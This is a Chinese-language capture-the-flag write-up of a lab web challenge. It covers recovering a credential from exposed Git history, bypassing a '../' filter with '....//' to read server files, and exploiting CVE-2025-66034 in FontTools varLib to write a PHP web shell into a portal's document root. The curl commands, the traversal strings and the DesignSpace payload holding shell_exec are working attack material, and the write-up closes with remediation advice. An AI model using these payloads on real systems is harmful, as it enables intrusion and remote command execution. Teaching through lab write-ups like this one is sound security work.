# 字体交付 — 官方题解

## 目标与入口

本 Challenge 只考察 Web 侧字体生成与客户交付流程。两个虚拟主机分别提供公开字体生成器和客户 Portal：

- `http://variatype.test/`：字体生成器。
- `http://portal.variatype.test/`：客户验证门户。

先将两个主机名都解析到靶机地址：

~~~text
<TARGET_IP> variatype.test portal.variatype.test
~~~

## Git 历史凭据

Portal 的 Git 元数据可匿名克隆。检查认证文件历史：

~~~bash
$ git clone http://portal.variatype.test/.git portal-source
$ git -C portal-source log --all -p -- auth.php
+    'gitbot' => 'MossyHarborSilverJuniperOrbitQuartz'
~~~

历史提交保留了 Portal 验证账户的旧凭据。当前版本从文档根目录外加载密码哈希，明文只留在 Git 历史中。使用恢复的凭据登录 Portal，确认 Dashboard 和 Project deliveries 页面可以访问。

## 文件读取边界

下载处理程序只对用户提供的文件名执行一次字符串替换，然后与交付目录拼接：

~~~php
$file = $_GET['f'] ?? '';
$file = str_replace('../', '', $file);
$filepath = __DIR__ . '/files/' . $file;
~~~

单次字符串替换不是路径规范化。相邻的点和斜杠可以在过滤后重新形成目录跳转语义。利用该问题读取 Nginx 虚拟主机配置和 Flask 源码：

~~~bash
$ curl -sS -b cookies.txt --get \
  --data-urlencode 'f=....//....//....//....//....//etc/nginx/sites-available/default' \
  http://portal.variatype.test/download.php

$ curl -sS -b cookies.txt --get \
  --data-urlencode 'f=....//....//....//....//....//opt/variatype/app.py' \
  http://portal.variatype.test/download.php
~~~

应用源码显示，字体生成器调用 FontTools 4.50.0 的 `varLib` CLI 处理 DesignSpace，并将结果写入 Portal 可访问的共享目录。

## FontTools 任意文件写入

CVE-2025-66034 影响 FontTools 4.60.2 之前的相关版本。受影响的 `varLib` CLI 没有充分限制 DesignSpace 的 variable-font 输出文件名；绝对路径可以让输出离开临时工作目录。与此同时，DesignSpace 的 `labelname` 内容会进入生成字体数据。

本 Lab 中 Flask 进程以 `variatype` 身份运行，属于 `www-data` 组；Portal 文档根目录对该组可写。将输出文件名指向 Portal 的 PHP 文档根目录，并在 labelname 中嵌入 PHP 内容：

~~~xml
<variable-font name="VariaType"
               filename="/var/www/portal.variatype.test/public/variatype-shell.php">
  <axis-subsets><axis-subset name="Weight"/></axis-subsets>
</variable-font>
<labelname xml:lang="en"><![CDATA[
VariaType output: <?php echo shell_exec($_REQUEST["cmd"]);?>]]]]><![CDATA[>]]></labelname>
~~~

上传时仍需提供有效且兼容的 TTF/OTF master fonts。生成完成后访问 PHP 文件，检查处理请求的系统身份：

~~~bash
$ curl -sS -d 'cmd=id' http://portal.variatype.test/variatype-shell.php
VariaType output: uid=33(www-data) gid=33(www-data) groups=33(www-data)
~~~

因此，本题答案是 `www-data`。

## 修复建议

- FontTools 应升级到 4.60.2 或更新版本，并在写入前规范化输出路径，拒绝绝对路径、目录跳转和符号链接逃逸。
- Portal 下载功能应使用安全文件 ID 映射，或在规范化后确认目标仍位于交付目录内。
- 生成文件应放在不可执行的独立目录；Web 服务账户不应拥有 PHP 文档根目录的任意写权限。

参考：FontTools 官方安全公告 [GHSA-768j-98cg-p3fv / CVE-2025-66034](https://github.com/advisories/GHSA-768j-98cg-p3fv)。
